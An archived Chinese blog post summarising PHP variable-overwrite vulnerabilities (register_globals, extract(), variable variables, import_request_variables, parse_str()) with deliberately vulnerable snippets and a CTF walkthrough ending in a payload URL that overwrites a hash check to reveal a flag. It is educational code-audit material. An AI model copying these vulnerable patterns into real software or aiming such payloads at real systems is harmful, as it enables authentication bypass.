---
title: PHP变量覆盖总结 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/variable-coverage
published_at: '2019-05-09'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- PHP
summary: 全局变量注册，本特性已自 PHP 5.3.0 起废弃并将自 PHP 5.4.0 起移除。
license: 版权归原作者所有
content_hash: sha256:cde29b2c0502fd0dd07cd2025e47e1e7cb87e88c1010dcb84448e1dbd5ab2bdc
---

> **原文标题**：PHP变量覆盖总结 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/variable-coverage>
> **发布日期**：2019-05-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# PHP变量覆盖总结

全局变量注册，本特性已自 PHP 5.3.0 起废弃并将自 PHP 5.4.0 起移除。

Y4er2019年5月9日3 分钟阅读

[#CTF](/tags/CTF/)[#PHP](/tags/PHP/)

文章目录

[register_global](#register_global)[extract()](#extract)[$$](#)[import_request_variables](#import_request_variables)[parse_str()](#parse_str)[总结](#总结)

最近做ctf遇到了很多次变量覆盖的问题，总结一下

## register_global

全局变量注册，本特性已自 PHP 5.3.0 起**废弃**并将自 PHP 5.4.0 起**移除**。

当在php.ini开启register_globals= On时，代码中的参数会被用户提交的参数覆盖掉。

看例子

```php
<?php
echo "Register_globals: " . (int)ini_get("register_globals") . "<br/>";
if ($auth) {
    echo "覆盖！";
}else{
    echo "没有覆盖";
}
```

当访问`http://127.0.0.1/1.php`时输出`没有覆盖`

但是当请求`http://127.0.0.1/1.php?auth=1`时会覆盖掉`$auth`输出`覆盖`。

## extract()

从数组中将变量导入到当前的符号表
直接看代码

```php
<?php
$auth=false;
extract($_GET);

if ($auth){
    echo "over";
}
```

同样请求`http://127.0.0.1/1.php?auth=1`时会覆盖掉`$auth`输出`over`。

## `$$`

`$$`符号在php中叫做`可变变量`，可以使变量名动态设置。举个例子

```php
<?php
$a='hello';
$$a='world';
echo "$a ${$a}";
echo "$a $hello";
?>
```

可以看到在这里`${$a}`等同于`$hello`，接着我们再来看怎么来进行变量覆盖

```php
$auth=0;
foreach ($_GET as $key => $value) {
    $$key=$value;
}
echo $auth;
```

在第二行中遍历了全局变量`$_GET`，第三行将key当作变量名，把value赋值。
那么我们传入`http://127.0.0.1/1.php?auth=1`时会将`$auth`的值覆盖为1

## import_request_variables

将 GET／POST／Cookie 变量导入到全局作用域中，如果你禁止了 register_globals，但又想用到一些全局变量，那么此函数就很有用。那么和register_globals存在相同的变量覆盖问题。

```php
$auth = '0';
import_request_variables('G');

if($auth == 1){
  echo "over!";
}
```

同样传入`http://127.0.0.1/1.php?auth=1`时会将`$auth`的值覆盖为1，输出`over!`

## parse_str()

将字符串解析成多个变量

```php
$a='aa';
$str = "a=test";
parse_str($str);
echo ${a};
```

可以看出来将$str解析为`$a='test'`，与parse_str()类似的函数还有mb_parse_str()，不在赘述。

我们来看一道ctf题，在我[上一篇文章ISCC的web4](https://y4er.com/post/iscc-2019/#web4)中也提到了.

源代码

```php
<?php
error_reporting(0);
include("flag.php");
$hashed_key = 'ddbafb4eb89e218701472d3f6c087fdf7119dfdd560f9d1fcbe7482b0feea05a';
$parsed = parse_url($_SERVER['REQUEST_URI']);
if(isset($parsed["query"])){
    $query = $parsed["query"];
    $parsed_query = parse_str($query);
    if($parsed_query!=NULL){
        $action = $parsed_query['action'];
    }

    if($action==="auth"){
        $key = $_GET["key"];
        $hashed_input = hash('sha256', $key);
        if($hashed_input!==$hashed_key){
            die("no");
        }

        echo $flag;
    }
}else{
    show_source(__FILE__);
}?>
```

在第五行将请求的URI通过`parse_url()`解析后赋值给`$parsed`变量。

在第八行将我们提交的`query`参数使用`parse_str`解析，这时就产生了变量覆盖的问题，我们可以通过query提交参数去覆盖变量。

接着往下看`$hashed_input!==$hashed_key`成立输出flag，此时`$hashed_input`我们可控，那么我们可以覆盖掉`$hashed_key`来使条件成立

`$hashed_input = hash('sha256', $key);`是sha256加密，那么我们可以传入`key=a`，此时`$hashed_input`等于`ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb`。

然后覆盖`$hashed_key`，传入`query=&hashed_key=ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb`覆盖掉。

这时payload为

```http
http://39.100.83.188:8066/?query=&hashed_key=ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb&action=auth&key=a
```

拿到flag

## 总结

代码审计中变量覆盖还算好找，希望自己细心，也希望这篇文章对大家有用处。

[← 上一篇**MSSQL 注入学习笔记**](/posts/mssql-injection-learn/)

[下一篇 →**ISCC 2019部分writeup**](/posts/iscc-2019/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年8月27日3 分钟阅读

## [网鼎杯2022 BadBean Hessian2反序列化](/posts/wangdingbei-badbean-hessian2/)

所以要找一个触发tostring的，给的版本是dubbo-2.7.14.jar，这个版本有一个任意tostring调用CVE-2021-43297 见。

[#CTF](/tags/CTF/)[#Java](/tags/Java/)[#Hessian](/tags/Hessian/)

[→](/posts/wangdingbei-badbean-hessian2/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)
